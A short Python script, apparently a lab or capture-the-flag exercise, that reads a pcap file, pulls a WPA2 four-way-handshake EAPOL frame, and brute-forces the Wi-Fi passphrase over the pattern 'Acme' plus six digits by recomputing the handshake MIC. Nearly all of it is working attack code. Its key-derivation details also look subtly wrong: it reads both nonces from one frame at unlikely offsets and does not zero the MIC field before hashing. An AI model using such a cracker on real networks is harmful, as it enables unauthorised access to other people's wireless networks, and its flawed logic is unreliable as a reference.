import hashlib, hmac, os, struct

PCAP = os.path.join(os.path.dirname(os.path.abspath(__file__)), "capture-7.pcap")
TARGET_FRAME = 166

def read_pcap(path):
    data = open(path, "rb").read()
    assert struct.unpack("<I", data[:4])[0] == 0xA1B2C3D4
    off, n = 24, 0
    while off < len(data):
        _ts, _tu, incl, _orig = struct.unpack("<IIII", data[off:off + 16])
        off += 16
        yield n + 1, data[off:off + incl]
        off += incl
        n += 1

pkt = None
for num, p in read_pcap(PCAP):
    if num == TARGET_FRAME:
        pkt = p
        break

i = pkt.find(bytes.fromhex("888e"))
EAPOL = pkt[i + 2:]
print(f"eapol: {len(EAPOL)} byte totali, body {len(EAPOL) - 4} (dichiarati {int.from_bytes(EAPOL[2:4], 'big')})")

ssid = b"Acme-WiFi"
AP  = bytes.fromhex("001a1ec17650")
STA = bytes.fromhex("8c8590524dce")
ANONCE = EAPOL[17:49]
SNONCE = EAPOL[49:81]
MIC    = EAPOL[81:97]
print("anonce:", ANONCE.hex())
print("snonce:", SNONCE.hex())
print("mic   :", MIC.hex())

def ptk_of(pmk):
    m, M = min(AP, STA), max(AP, STA)
    n, N = min(ANONCE, SNONCE), max(ANONCE, SNONCE)
    return b"".join(
        hmac.new(pmk, b"Pairwise key expansion\x00" + m + M + n + N + bytes([x]), hashlib.sha1).digest()
        for x in range(4)
    )[:64]

def test(pwd):
    pmk = hashlib.pbkdf2_hmac("sha1", pwd, ssid, 4096, 32)
    kck = ptk_of(pmk)[:16]
    return hmac.new(kck, EAPOL, hashlib.sha1).digest()[:16] == MIC

found = None
for i in range(1000000):
    pwd = f"Acme{i:06d}".encode()
    if test(pwd):
        found = pwd
        break

print("passphrase:", found.decode() if found else "non trovata")
